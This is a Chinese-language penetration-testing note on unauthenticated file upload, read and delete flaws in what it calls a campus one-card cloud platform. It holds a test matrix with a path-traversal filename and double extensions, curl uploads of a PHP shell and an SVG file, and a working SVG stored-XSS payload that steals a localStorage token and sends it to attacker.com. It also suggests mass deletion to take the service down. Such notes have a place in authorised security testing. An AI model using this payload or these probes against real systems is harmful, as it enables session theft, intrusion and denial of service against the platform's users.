# 文件上传接口系统测试矩阵

> 来源：某校园一卡通云平台 — /file/Files 未授权上传完整测试

---

## 快速检测清单

| 测试维度 | 方法 | 预期结果 |
|----------|------|---------|
| 是否需要 Token | 不带 Authorization 头直接 POST | 未授权 → 漏洞 |
| 扩展名白名单 | jpg/png/svg/html/jsp/php 逐个试 | 确认白名单范围 |
| 双重扩展名 | shell.jpg.php, test.svg.html | 看后端取哪个扩展名 |
| 路径遍历文件名 | ../../etc/passwd.jpg | 是否过滤 ../ |
| Content-Type 伪造 | 传 PHP 代码但 CT 设为 image/jpeg | 是否只验 CT 不验扩展名 |
| 超大文件 | 10MB 随机文件 | 大小限制 |
| 特殊字符 | 中文/空格/括号文件名 | 字符处理 |
| 空文件 | 0 字节 | 边界条件 |
| 请求方法 | PUT/DELETE 替代 POST | 是否有额外操作 |
| 文件读取 | GET /file/{id} | 是否未授权可读 |
| 文件删除 | POST /file/delete | 是否未授权可删 |

## 扩展名白名单测试

```bash
# 正常格式
curl -F "file=@test.jpg" https://target.com/file/upload    # 200

# 危险格式
curl -F "file=@shell.php" https://target.com/file/upload   # 拒绝

# SVG → 可嵌 JS，属于存储型 XSS
curl -F "file=@xss.svg" https://target.com/file/upload     # 往往通过!
```

## SVG 存储型 XSS Payload

```xml
<?xml version="1.0"?>
<svg xmlns="http://www.w3.org/2000/svg">
  <script>
    // 窃取 localStorage Token
    var t = localStorage.getItem('token');
    new Image().src = 'https://attacker.com/s?t=' + encodeURIComponent(t);
  </script>
</svg>
```

**触发条件**：管理员预览 SVG 时，浏览器渲染 `<svg>` 标签内的 `<script>` 即执行。

**限制**：`<img src="data:svg...">` 不会执行脚本，必须是 `<object>`/`<iframe>`/`innerHTML` 方式加载。

## 关键提醒

- 文件上传 + 文件读取 + 文件删除 三者都未授权 = 完整文件管理控制
- Spring Boot 后端图片马无法 RCE（Java 不解析 PHP），但可以用于间接攻击
- 删除操作的战术价值不亚于上传：批量删除可造成服务不可用
